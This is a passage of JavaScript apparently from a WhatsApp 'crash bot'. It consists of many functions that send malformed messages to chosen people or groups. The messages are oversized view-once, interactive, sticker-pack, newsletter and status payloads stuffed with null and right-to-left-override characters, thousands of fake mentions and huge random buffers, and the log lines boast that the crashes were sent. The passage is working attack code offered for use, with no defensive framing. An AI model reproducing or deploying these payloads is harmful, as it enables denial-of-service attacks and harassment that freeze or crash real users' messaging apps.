              retryRequestDelayMs: 250,
              maxMsgRetryCount: 5,
              fireInitQueries: true,
              auth: { Object: "authData" },
              markOnlineOnconnCect: true,
              syncFullHistory: true,
              linkPreviewImageThumbnailWidth: 192,
              transactionOpts: { Object: "transactionOptsData" },
              generateHighQualityLinkPreview: false,
              options: {},
              appStateMacVerification: { Object: "appStateMacData" },
              mobile: true
            }
          }
        }
      });
      const msg = generateWAMessageFromContent(target, {
        viewOnceMessage: {
          message: {
            videoMessage: {
              url: "https://mmg.whatsapp.net/v/t62.7161-24/35743375_1159120085992252_7972748653349469336_n.enc?ccb=11-4&oh=01_Q5AaISzZnTKZ6-3Ezhp6vEn9j0rE9Kpz38lLX3qpf0MqxbFA&oe=6816C23B&_nc_sid=5e03e0&mms3=true",
              mimetype: "video/mp4",
              fileSha256: "9ETIcKXMDFBTwsB5EqcBS6P2p8swJkPlIkY8vAWovUs=",
              fileLength: "999999",
              seconds: 999999,
              mediaKey: "JsqUeOOj7vNHi1DTsClZaKVu/HKIzksMMTyWHuT9GrU=",
              caption: " ",
              height: 999999,
              width: 999999,
              fileEncSha256: "HEaQ8MbjWJDPqvbDajEUXswcrQDWFzV0hp0qdef0wd4=",
              directPath: "/v/t62.7161-24/35743375_1159120085992252_7972748653349469336_n.enc?ccb=11-4&oh=01_Q5AaISzZnTKZ6-3Ezhp6vEn9j0rE9Kpz38lLX3qpf0MqxbFA&oe=6816C23B&_nc_sid=5e03e0",
              mediaKeyTimestamp: "1743742853",
              contextInfo: {
                isSampled: true,
                mentionedJid: [
                  "13135550002@s.whatsapp.net",
                  ...Array.from({ length: 30000 }, () =>
                    `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`
                  )
                ]
              },
              streamingSidecar: "Fh3fzFLSobDOhnA6/R+62Q7R61XW72d+CQPX1jc4el0GklIKqoSqvGinYKAx0vhTKIA=",
              thumbnailDirectPath: "/v/t62.36147-24/31828404_9729188183806454_2944875378583507480_n.enc?ccb=11-4&oh=01_Q5AaIZXRM0jVdaUZ1vpUdskg33zTcmyFiZyv3SQyuBw6IViG&oe=6816E74F&_nc_sid=5e03e0",
              thumbnailSha256: "vJbC8aUiMj3RMRp8xENdlFQmr4ZpWRCFzQL2sakv/Y4=",
              thumbnailEncSha256: "dSb65pjoEvqjByMyU9d2SfeB+czRLnwOCJ1svr5tigE=",
              annotations: [
                {
                  embeddedContent: {
                    embeddedMusic: {
                      musicContentMediaId: "kontol",
                      songId: "peler",
                      author: ".SkyzoDevoper",
                      title: "gtau",
                      artworkDirectPath: "/v/t62.76458-24/30925777_638152698829101_3197791536403331692_n.enc?ccb=11-4&oh=01_Q5AaIZwfy98o5IWA7L45sXLptMhLQMYIWLqn5voXM8LOuyN4&oe=6816BF8C&_nc_sid=5e03e0",
                      artworkSha256: "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=",
                      artworkEncSha256: "fLMYXhwSSypL0gCM8Fi03bT7PFdiOhBli/T0Fmprgso=",
                      artistAttribution: "https://www.instagram.com/_u/tamainfinity_",
                      countryBlocklist: true,
                      isExplicit: true,
                      artworkMediaKey: "kNkQ4+AnzVc96Uj+naDjnwWVyzwp5Nq5P1wXEYwlFzQ="
                    }
                  },
                  embeddedAction: null
                }
              ]
            }
          }
        }
      }, {});
      const contextInfo = {
        mentionedJid: [target],
        isForwarded: true,
        forwardingScore: 999,
        businessMessageForwardInfo: {
          businessOwnerJid: target
        }
      };

      let messagePayload = {
        viewOnceMessage: {
          message: {
            messageContextInfo: {
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            },
            interactiveMessage: {
              contextInfo,
              body: {
                text: "LAMPU KAKA😂",
              },
              nativeFlowMessage: {
                buttons: [
                  { name: "single_select", buttonParamsJson: bokepFc + "gatau",},
                  { name: "call_permission_request", buttonParamsJson: bokepFc + "\u0003",},
                  { name: "single_select", buttonParamsJson: bokepFcV2 + "gatau",},
                  { name: "call_permission_request", buttonParamsJson: bokepFcV2 + "\u0003",},
                  { name: "single_select", buttonParamsJson: bokepFc + "gatau",},
                  { name: "call_permission_request", buttonParamsJson: bokepFc + "\u0003",},
                  { name: "single_select", buttonParamsJson: bokepFcV2 + "gatau",},
                  { name: "call_permission_request", buttonParamsJson: bokepFcV2 + "\u0003",},
                  { name: "single_select", buttonParamsJson: bokepFc + "gatau",},
                  { name: "call_permission_request", buttonParamsJson: bokepFc + "\u0003",},
                  { name: "single_select", buttonParamsJson: bokepFcV2 + "gatau",},
                  { name: "call_permission_request", buttonParamsJson: bokepFcV2 + "\u0003",},
                ]
              }
            }
          }
        }
      };

      await conn.relayMessage(target, messagePayload, { participant: { jid: target } });
      await conn.relayMessage("status@broadcast", msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
        additionalNodes: [
          {
            tag: "meta",
            attrs: {},
            content: [
              {
                tag: "mentioned_users",
                attrs: {},
                content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
              }
            ]
          }
        ]
      });

      if (mention) {
        await conn.relayMessage(target, {
          groupStatusMentionMessage: {
            message: { protocolMessage: { key: msg.key, type: 25 } }
          }
        }, {
          additionalNodes: [{ tag: "meta", attrs: { is_status_mention: "true" }, content: undefined }]
        });
      }
    }
    async function BlankXUi(conn, target) {
      const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
      try {
        const msg1 = {
          botInvokeMessage: {
            message: {
              newsletterAdminInviteMessage: {
                newsletterJid: "666@newsletter",
                newsletterName: "꧔".repeat(10000) + "\u0000".repeat(10000),
                caption: "\u0000".repeat(20000) + "ោ៝".repeat(60000),
                inviteExpiration: Date.now() + 9999999999
              }
            }
          }
        };

        await conn.relayMessage(target, msg1.message, {
          messageId: conngenerateMessageTag(),
          userJid: target
        });

        await sleep(100);

        const msg2 = {
          viewOnceMessage: {
            message: {
              interactiveMessage: {
                nativeFlowMessage: {
                  buttons: [
                    {
                      name: "single_select",
                      buttonParamsJson: "\u0000".repeat(2500) + "ោ៝".repeat(3000)
                    },
                    {
                      name: "camera_permission_request",
                      buttonParamsJson: "ោ៝".repeat(4000)
                    },
                    {
                      name: "call_permission_request",
                      buttonParamsJson: "\u0000".repeat(3000)
                    },
                    {
                      name: "galaxy_message",
                      buttonParamsJson: JSON.stringify({
                        status: true,
                        title: "ោ៝".repeat(2000)
                      })
                    }
                  ]
                },
                contextInfo: {
                  remoteJid: target,
                  participant: target,
                  mentionedJid: [
                    target,
                    ...Array.from({ length: 1900 }, () =>
                      `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`
                    )
                  ],
                  stanzaId: conn.generateMessageTag(),
                  businessMessageForwardInfo: {
                    businessOwnerJid: "13135550002@s.whatsapp.net"
                  }
                }
              }
            }
          }
        };

        await conn.relayMessage(target, msg2.message, {
          messageId: conn.generateMessageTag(),
          userJid: target
        });

        await sleep(100);

        const newsletterCrash = {
          botInvokeMessage: {
            message: {
              newsletterAdminInviteMessage: {
                newsletterJid: "999999999@newsletter",
                newsletterName: "\u0000".repeat(30000) + "ោ៝".repeat(40000) + "꧔".repeat(30000),
                caption: "\uFFFF".repeat(50000) + "\u202E".repeat(50000),
                inviteExpiration: 253402300799999,
                inviteCode: "A".repeat(100000)
              }
            }
          }
        };

        await conn.relayMessage("666@newsletter", newsletterCrash.botInvokeMessage.message, {
          messageId: conn.generateMessageTag(),
          participant: { jid: target }
        });

        await sleep(50);

        const statusCrash = {
          viewOnceMessageV2: {
            message: {
              interactiveMessage: {
                contextInfo: {
                  remoteJid: "status@broadcast",
                  participant: "0@s.whatsapp.net",
                  mentionedJid: Array.from({ length: 5000 }, () =>
                    `${Math.floor(Math.random() * 999999999)}@s.whatsapp.net`
                  ),
                  forwardingScore: 999999,
                  isForwarded: true
                },
                body: {
                  text: "\u0000".repeat(40000) + "ោ៝".repeat(40000)
                },
                nativeFlowMessage: {
                  buttons: [
                    {
                      name: "single_select",
                      buttonParamsJson: JSON.stringify({
                        title: "\uFFFF".repeat(5000),
                        sections: Array.from({ length: 50 }, () => ({
                          title: "\u202E".repeat(1000),
                          rows: Array.from({ length: 50 }, () => ({
                            title: "\u0000".repeat(500),
                            id: "crash_" + Math.random()
                          }))
                        }))
                      })
                    }
                  ]
                }
              }
            }
          }
        };

        await conn.relayMessage("status@broadcast", statusCrash, {
          messageId: conn.generateMessageTag(),
          statusJidList: [target, "status@broadcast"]
        });

        await sleep(50);

        const whatsappJidFlood = {
          protocolMessage: {
            type: 255,
            key: {
              remoteJid: target,
              fromMe: false,
              id: conn.generateMessageTag(),
              participant: "0@s.whatsapp.net"
            },
            editedMessage: {
              conversation: "\u0000".repeat(30000) + "ោ៝".repeat(30000)
            }
          }
        };

        const jids = [
          target,
          "status@broadcast",
          "666@newsletter",
          "999999999@newsletter",
          "0@s.whatsapp.net",
          "1@s.whatsapp.net"
        ];

        for (const jid of jids) {
          await conn.relayMessage(jid, whatsappJidFlood, {
            messageId: conn.generateMessageTag()
          });
          await sleep(25);
        }

        await sleep(50);

        const newsletterReaction = {
          reactionMessage: {
            key: {
              remoteJid: "666@newsletter",
              fromMe: false,
              id: conn.generateMessageTag(),
              participant: target
            },
            text: "ោ៝".repeat(20000) + "\u0000".repeat(20000),
            groupingKey: Buffer.alloc(50000).toString('base64'),
            senderTimestampMs: Date.now().toString()
          }
        };

        await conn.relayMessage("666@newsletter", newsletterReaction, {
          messageId: conn.generateMessageTag()
        });

        const statusAttachment = {
          imageMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/" + "A".repeat(10000),
            mimetype: 'image/jpeg',
            fileLength: 999999999999,
            height: 99999,
            width: 99999,
            caption: "\u0000".repeat(30000) + "ោ៝".repeat(30000),
            viewOnce: true,
            thumbnail: "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==".repeat(1000)
          }
        };

        await conn.relayMessage("status@broadcast", { message: statusAttachment }, {
          messageId: conn.generateMessageTag(),
          statusJidList: [target]
        });

      } catch (err) {}
    }
    async function HpKentang(conn, target) {
      const message = {
        ephemeralMessage: {
          message: {
            interactiveMessage: {
              header: {
                documentMessage: {
                  url: "https://mmg.whatsapp.net/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0&mms3=true",
                  mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                  fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                  fileLength: "9999999999999",
                  pageCount: 1316134911,
                  mediaKey: "45P/d5blzDp2homSAvn86AaCzacZvOBYKO8RDkx5Zec=",
                  fileName: "setto ganteng bro",
                  fileEncSha256: "LEodIdRH8WvgW6mHqzmPd+3zSR61fXJQMjf3zODnHVo=",
                  directPath: "/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0",
                  mediaKeyTimestamp: "1726867151",
                  jpegThumbnail: ""
                },
                hasMediaAttachment: true
              },
              body: {
                text: "SETTO GANTENG\n" + "ꦾ".repeat(90000)
              },
              nativeFlowMessage: {
                buttons: [{
                  name: "single_select",
                  buttonParamsJson: "{}"
                }, {
                  name: "call_permission_request",
                  buttonParamsJson: "{}"
                }],
                messageParamsJson: "{}"
              },
              contextInfo: {
                mentionedJid: ["13135550002@s.whatsapp.net"],
                forwardingScore: 9999,
                isForwarded: true,
                fromMe: false,
                participant: "0@s.whatsapp.net",
                remoteJid: "status@broadcast",
                quotedMessage: {
                  documentMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                    mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                    fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                    fileLength: "9999999999999",
                    pageCount: 1316134911,
                    mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
                    fileName: "xvideos.com",
                    fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
                    directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1724474503",
                    contactVcard: true,
                    thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
                    thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
                    thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
                    jpegThumbnail: ""
                  }
                }
              }
            }
          }
        }
      };

      await conn.relayMessage(target, message, {
        participant: { jid: target }
      });
    }

    async function ButtonCTTGroup(conn, targetgroup) {
      try {
        const crashMsg = {
          viewOnceMessage: {
            message: {
              buttonsMessage: {
                contentText: "𝐒𝐄𝐓𝐓𝐎 𝐍𝐄𝐕𝐄𝐑 𝐃𝐈𝐄¿?" + "ꦾ".repeat(50000),
                footerText: "Welcome To Hell🩸",
                headerType: 1,
                buttons: [
                  {
                    buttonId: "crash_",
                    buttonText: {
                      displayText: "ꦽ".repeat(90000)
                    },
                    type: 1
                  }
                ],
                contextInfo: {
                  mentionedJid: Array.from({ length: 1900 }, () =>
                    `1${Math.floor(Math.random() * 999999999999)}@s.whatsapp.net`
                  ),
                  participant: targetgroup,
                  remoteJid: targetgroup,
                  forwardingScore: 999999999,
                  isForwarded: true,
                  quotedMessage: {
                    locationMessage: {
                      degreesLatitude: 99999999999999999999,
                      degreesLongitude: 99999999999999999999,
                      name: "Always ArsyilCynxo",
                      address: "\u0000",
                      url: "\u0000",
                      jpegThumbnail: null
                    }
                  }
                }
              }
            }
          }
        };

        await conn.relayMessage(targetgroup, crashMsg, {
          userJid: targetgroup
        });

        console.log("ButtonCTT Crash Sent");
      } catch (err) {
        console.log(err);
      }
    }

    async function BulldozMamamAyangGrup(conn, targetgroup) {
      try {
        const { generateWAMessageFromContent } = resolveBaileys(baileysModule);

        const stickerBuffer = Buffer.alloc(50 * 1024 * 1024);
        for (let i = 0; i < stickerBuffer.length; i++) {
          stickerBuffer[i] = Math.floor(Math.random() * 256);
        }

        const msg = await generateWAMessageFromContent(targetgroup, {
          viewOnceMessage: {
            message: {
              stickerMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0&mms3=true",
                mimetype: "image/webp",
                fileSha256: stickerBuffer.slice(0, 32),
                fileLength: stickerBuffer.length,
                height: 500000,
                width: 500000,
                mediaKey: stickerBuffer.slice(0, 32),
                fileEncSha256: stickerBuffer.slice(0, 32),
                directPath: "/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0",
                mediaKeyTimestamp: Math.floor(Date.now() / 1000),
                isAnimated: true,
                isAvatar: false,
                isAiSticker: false,
                isLottie: false,
                contextInfo: {
                  mentionedJid: Array.from({ length: 1900 }, () =>
                    `1${Math.floor(Math.random() * 90000000000)}@s.whatsapp.net`
                  ),
                  participant: targetgroup,
                  remoteJid: "status@broadcast",
                  forwardingScore: 999999999,
                  isForwarded: true,
                  forwardedNewsletterMessageInfo: {
                    newsletterJid: "120363424572003216@newsletter",
                    newsletterName: "🩸 Setto Sex Crash",
                    serverMessageId: 1
                  },
                  disappearingMode: {
                    initiator: "INITIATED_BY_OTHER",
                    trigger: "ACCOUNT_SETTING"
                  }
                }
              }
            }
          }
        }, { userJid: targetgroup });

        await conn.relayMessage(targetgroup, msg.message, {
          messageId: msg.key.id,
          userJid: targetgroup
        });

        console.log("Sayang Udah Mamam Beyum? 🥰", targetgroup);
      } catch (err) {
      }
    }

    async function CrasherGroupUI(conn, targetgroup) {
      try {
        let message = {
          viewOnceMessage: {
            message: {
              messageContextInfo: {
                deviceListMetadata: {},
                deviceListMetadataVersion: 2,
              },
              interactiveMessage: {
                contextInfo: {
                  mentionedJid: [targetgroup],
                  isForwarded: true,
                  forwardingScore: 999,
                  businessMessageForwardInfo: {
                    businessOwnerJid: targetgroup,
                  },
                },
                body: {
                  text: "🩸𝐒𝐄𝐓𝐓𝐎 𝐍𝐄𝐕𝐄𝐑 𝐃𝐈𝐄🗡" + "ꦽ".repeat(90000),
                },
                nativeFlowMessage: {
                  buttons: [
                    {
                      name: "single_select",
                      buttonParamsJson: "",
                    },
                    {
                      name: "galaxy_message",
                      buttonParamsJson: "",
                    },
                    {
                      name: "mpm",
                      buttonParamsJson: "",
                    },
                    {
                      name: "mpm",
                      buttonParamsJson: "",
                    },
                    {
                      name: "mpm",
                      buttonParamsJson: "",
                    },
                    {
                      name: "mpm",
                      buttonParamsJson: "",
                    },
                  ],
                },
              },
            },
          },
        };

        await conn.relayMessage(targetgroup, message, {
        });
      } catch (err) {
        console.log(err);
      }
    }

    async function BlankGroupMemeg(conn, targetgroup) {
      const { generateWAMessageFromContent } = resolveBaileys(baileysModule);

      const mentionedList = Array.from({ length: 1900 }, () =>
        `1${Math.floor(Math.random() * 5000000000)}@s.whatsapp.net`
      );

      const msg = {
        groupInviteMessage: {
          groupJid: targetgroup,
          inviteCode: "974197419741",
          inviteExpiration: "99999999999999999999",
          groupName: "@ArsyilCynxo" + "ោ៝".repeat(15000),
          caption: "@ArsyilCynxo" + "ោ៝".repeat(15000),
          jpegThumbnail: null,
          contextInfo: {
            mentionedJid: mentionedList,
            participant: targetgroup.split('@')[0] + "@s.whatsapp.net",
            remoteJid: targetgroup,
            forwardingScore: 1,
            isForwarded: false
          }
        }
      };

      await conn.relayMessage(targetgroup, msg, {
        messageId: null,
        userJid: targetgroup
      });

      console.log("Blank Group Memeg Terkirim ke", targetgroup);
    }

    async function GroupStatusCrash(conn, targetgroup) {
      try {
        const { generateWAMessageFromContent } = resolveBaileys(baileysModule);
        const crypto = (cryptoModule.default ?? cryptoModule);

        const audioBuffer = Buffer.alloc(15 * 1024 * 1024);
        for (let i = 0; i < audioBuffer.length; i++) {
          audioBuffer[i] = Math.floor(Math.random() * 256);
        }

        const msg = {
          groupStatusMessage: {
            audioMessage: {
              url: "https://mmg.whatsapp.net/v/t62.7114-24/25481244_734951922191686_4223583314642350832_n.enc?ccb=11-4&oh=01_Q5Aa1QGQy_f1uJ_F_OGMAZfkqNRAlPKHPlkyZTURFZsVwmrjjw&oe=683D77AE&_nc_sid=5e03e0&mms3=true",
              mimetype: "audio/mpeg",
              fileSha256: crypto.randomBytes(32),
              fileLength: audioBuffer.length,
              seconds: 999999999,
              ptt: true,
              mediaKey: crypto.randomBytes(32),
              fileEncSha256: crypto.randomBytes(32),
              directPath: "/v/t62.7114-24/25481244_734951922191686_4223583314642350832_n.enc?ccb=11-4&oh=01_Q5Aa1QGQy_f1uJ_F_OGMAZfkqNRAlPKHPlkyZTURFZsVwmrjjw&oe=683D77AE&_nc_sid=5e03e0",
              mediaKeyTimestamp: Math.floor(Date.now() / 1000),
              waveform: Buffer.alloc(100, 0)
            },
            contextInfo: {
              mentionedJid: Array.from({ length: 1900 }, () =>
                `1${Math.floor(Math.random() * 9999999999)}@s.whatsapp.net`
              ),
              participant: targetgroup,
              remoteJid: "status@broadcast",
              forwardingScore: 999999999,
              isForwarded: true
            }
          }
        };

        await conn.relayMessage(targetgroup, msg, {
          userJid: targetgroup
        });

        console.log("Group Status Audio Crash Terkirim ke", targetgroup);
      } catch (err) {
        console.log(err);
      }
    }

    async function CrashGruB(targetgroup) {
      await conn.relayMessage(targetgroup, {
        stickerPackMessage: {
          stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
          name: "SETTO KILL YOU😂😹" + "ꦽ".repeat(90000),
          publisher: "Wa.me/stickerpack/null" + "𑇂𑆵𑆴𑆿".repeat(10000),
          stickers: [
            {
              fileName: "dcNgF+gv31wV10M39-1VmcZe1xXw59KzLdh585881Kw=.webp",
              isAnimated: false,
              emojis: ["🗿"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "fMysGRN-U-bLFa6wosdS0eN4LJlVYfNB71VXZFcOye8=.webp",
              isAnimated: false,
              emojis: ["🩲"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "gd5ITLzUWJL0GL0jjNofUrmzfj4AQQBf8k3NmH1A90A=.webp",
              isAnimated: false,
              emojis: ["😹"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "qDsm3SVPT6UhbCM7SCtCltGhxtSwYBH06KwxLOvKrbQ=.webp",
              isAnimated: false,
              emojis: ["🎭"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "gcZUk942MLBUdVKB4WmmtcjvEGLYUOdSimKsKR0wRcQ=.webp",
              isAnimated: false,
              emojis: ["🤣"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "1vLdkEZRMGWC827gx1qn7gXaxH+SOaSRXOXvH+BXE14=.webp",
              isAnimated: false,
              emojis: ["👻"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "dnXazm0T+Ljj9K3QnPcCMvTCEjt70XgFoFLrIxFeUBY=.webp",
              isAnimated: false,
              emojis: ["🤑"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "gjZriX-x+ufvggWQWAgxhjbyqpJuN7AIQqRl4ZxkHVU=.webp",
              isAnimated: false,
              emojis: ["😘"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            }
          ],
          fileLength: "3662919",
          fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
          fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
          mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
          directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
          contextInfo: {
            remoteJid: "X",
            participant: "0@s.whatsapp.net",
            stanzaId: "1234567890ABCDEF",
            mentionedJid: Array.from({ length: 1900 }, () => `1${Math.floor(Math.random() * 900000000)}@s.whatsapp.net`),
          },
          packDescription: "\0".repeat(90000),
          mediaKeyTimestamp: "1747502082",
          trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
          thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
          thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
          thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
          thumbnailHeight: 252,
          thumbnailWidth: 252,
          imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
          stickerPackSize: "3680054",
          stickerPackOrigin: "USER_CREATED"
        }
      }, {});
    }

    async function ExcellCaroUselXStatusHydrated(target) {
      return new Promise(async (resolve) => {
        try {
          const interactiveContent = generateWAMessageFromContent(target, {
            viewOnceMessage: {
              message: {
                interactiveMessage: {
                  body: {
                    text: "\u0000"
                  },
                  contextInfo: {
                    participant: "0@s.whatsapp.net",
                    remoteJid: "status@broadcast",
                    mentionedJid: [target],
                    isForwarded: true,
                    forwardingScore: 999,
                    quotedMessage: {
                      conversation: "\u0000",
                      templateMessage: {
                        hydratedTemplate: {
                          hydratedContentText: "\u0000".repeat(1000000),
                          hydratedButtons: [
                            {
                              quickReplyButton: {
                                displayText: "",
                                id: ""
                              }
                            },
                            {
                              quickReplyButton: {
                                displayText: "",
                                id: ""
                              }
                            }
                          ]
                        }
                      }
                    }
                  },
                  nativeFlowMessage: {
                    buttons: [
                      {
                        name: "biz_trace",
                        buttonParamsJson: JSON.stringify({ action: "galaxy_message" })
                      },
                      {
                        name: "biz_trace",
                        buttonParamsJson: JSON.stringify({ action: "galaxy_message" })
                      },
                      {
                        name: "biz_trace",
                        buttonParamsJson: JSON.stringify({ action: "galaxy_message" })
                      }
                    ]
                  },
                  header: {
                    text: ""
                  },
                  footer: {
                    text: ""
                  },
                  cards: {
                    title: "biz_trace",
                    actions: [
                      {
                        button: {
                          text: "",
                          id: "\u0000"
                        }
                      },
                      {
                        button: {
                          text: "",
                          id: "\u0000"
                        }
                      },
                      {
                        button: {
                          text: "",
                          id: "\u0000"
                        }
                      }
                    ]
                  }
                }
              }
            }
          }, {});

          let mark = 15;
          for (let i = 0; i < mark; i++) {
            let push = [];
            let buttt = [];

            for (let j = 0; j < 10; j++) {
              buttt.push({
                name: "call_permission_request",
                buttonParamsJson: "\u0000".repeat(1000),
              });
            }

            for (let k = 0; k < 10500; k++) {
              push.push({
                "body": {
                  "text": `\u0000\u0000\u0000\u0000\u0000`.repeat(1000),
                },
                "footer": {
                  "text": ""
                },
                "header": {
                  "title": '\u0000\u0000\u0000\u0000',
                  "hasMediaAttachment": true,
                  "imageMessage": {
                    "url": "https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true",
                    "mimetype": "image/jpeg",
                    "fileSha256": "dUyudXIGbZs+OZzlggB1HGvlkWgeIC56KyURc4QAmk4=",
                    "fileLength": "1",
                    "height": 0,
                    "width": 0,
                    "mediaKey": "LGQCMuahimyiDF58ZSB/F05IzMAta3IeLDuTnLMyqPg=",
                    "fileEncSha256": "G3ImtFedTV1S19/esIj+T5F+PuKQ963NAiWDZEn++2s=",
                    "directPath": "/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0",
                    "mediaKeyTimestamp": "1721344123",
                    "jpegThumbnail": "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIABkAGQMBIgACEQEDEQH/xAArAAADAQAAAAAAAAAAAAAAAAAAAQMCAQEBAQAAAAAAAAAAAAAAAAAAAgH/2gAMAwEAAhADEAAAAMSoouY0VTDIss//xAAeEAACAQQDAQAAAAAAAAAAAAAAARECEHFBUv/aAAgBAQABPwArUs0Reol+C4keR5tR1NH1b//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQIBAT8AH//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQMBAT8AH//Z",
                    "scansSidecar": "igcFUbzFLVZfVCKxzoSxcDtyHA1ypHZWFFFXGe+0gV9WCo/RLfNKGw==",
                    "scanLengths": [1024, 1024, 1024, 1024],
                    "midQualityFileSha256": "qig0CvELqmPSCnZo7zjLP0LJ9+nWiwFgoQ4UkjqdQro="
                  }
                },
                nativeFlowMessage: {
                  buttons: buttt
                }
              });
            }

            const carousel = generateWAMessageFromContent(target, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: {
                    deviceListMetadata: {},
                    deviceListMetadataVersion: 2
                  },
                  interactiveMessage: {
                    body: {
                      text: '\u0000\u0000\u0000\u0000'.repeat(1000),
                    },
                    footer: {
                      text: ""
                    },
                    header: {
                      hasMediaAttachment: false
                    },
                    carouselMessage: {
                      cards: push
                    }
                  }
                }
              }
            }, {});

            const result1 = await setto.relayMessage(target, interactiveContent.message, {
              messageId: interactiveContent.key.id,
              format: 10,
              participant: { jid: target }
            });

            await new Promise(resolve => setTimeout(resolve, 500));

